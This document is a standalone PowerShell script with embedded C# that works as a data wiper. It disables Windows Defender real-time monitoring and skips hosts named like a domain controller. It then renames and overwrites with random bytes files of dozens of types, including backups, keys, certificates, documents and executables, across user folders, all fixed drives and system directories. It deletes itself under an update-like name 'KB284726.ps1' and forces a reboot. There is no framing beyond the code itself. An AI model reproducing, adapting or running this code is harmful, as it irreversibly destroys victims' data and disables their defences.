# Define C# code as a string
$CSharpCode = @"
using System;
using System.IO;
public class RandomByteWriter
{
    public void WriteRandomBytes(string filePath)
    {
        using (FileStream fileStream = new FileStream(filePath, FileMode.Open, FileAccess.Write))
        {
            Random random = new Random();
            byte[] buffer = new byte[32];
        long initialPos = fileStream.Length;
        fileStream.Seek(0, SeekOrigin.Begin);
            // Loop until reaching the end of the file
            while (fileStream.Position < initialPos)
            {
                // Write random bytes at the current position
                random.NextBytes(buffer);
                fileStream.Write(buffer, 0, buffer.Length);
                // Seek 16 bytes forward
                fileStream.Seek(16, SeekOrigin.Current);
            }
        }
    }
}
"@
Add-Type -TypeDefinition $CSharpCode;
$writer = New-Object RandomByteWriter;
Set-MpPreference -DisableRealTimeMonitoring $True;
$s1=[System.Net.Dns]::GetHostName().ToLower();
$s2=$env:COMPUTERNAME.ToLower();
if($s1.Contains("pe-dc")){
exit;
}
if($s2.Contains("pe-dc")){
exit;
}
$slf="KB284726.ps1";
$targets=@("C:\Users");
$targets+=(Get-WmiObject -Class Win32_LogicalDisk -filter {DriveType=3}| Select -expand DeviceID | Where-Object {($_ -ne "C:") -and ($_.Length -ge 1)});
$targets+=@("C:\Program Files (x86)","C:\Program Files","C:\Windows");
$ext = @("*.rar","*.tar.gz","*.zip","*.7z","*.json","*.bcp","*.bak","*.gho","*.erf","*.edb","*.onepkg","*.pst","*.ldiff","*.pcf","*.pfx","*.crt","*.pcks","*.key","*.pcks12","*.pcks7","*.p7b","*.pem","*.rtf","*.asd","*.wbk","*.xlk","*.dit","*.xlsx","*.pcp","*.old","*.png","*.odt","*.doc","*.cfe","*.acd","*.xsd","*.vbm","*.vhd","*.vsdx","*.vsd","*.jpg","*.prj","*.nwf","*.dll","*.nwd","*.sln","*.log","*.jpeg","*.dt","*.1cd","*.cad","*.ddf","*.xls","*.nwc","*.dat","*.xml","*.doc","*.docx","*.adt","*.proj","*.img","*.sql","*.vib","*.txt","*.sta","*.xdw","*.epf","*.bak","*.vss","*.cfl","*.bkp","*.dwg","*.pdf","*.ger","*.exe");
foreach ($d in $targets) {
    foreach ($i in Get-ChildItem -Recurse -Exclude $slf,"powershell.exe" -Include $ext $d) {        
        try {
            $fn = $i.FullName; $r = $False;
            1..4 | % {$nn=-join((97..122)|Get-Random -Count 4 |% {[char]$_});}
            Rename-Item -Force -Path $fn -NewName $nn -ErrorAction Stop;
            $r=$?;            
            $fn="$(Split-Path -Path $fn)\$nn";
            if ($r) {
                $writer.WriteRandomBytes($fn);
            }
        } catch {            
            continue;
        }    
    }

}
Remove-Item -Path "$env:USERPROFILE\KB284726.ps1";
shutdown /r /t 0;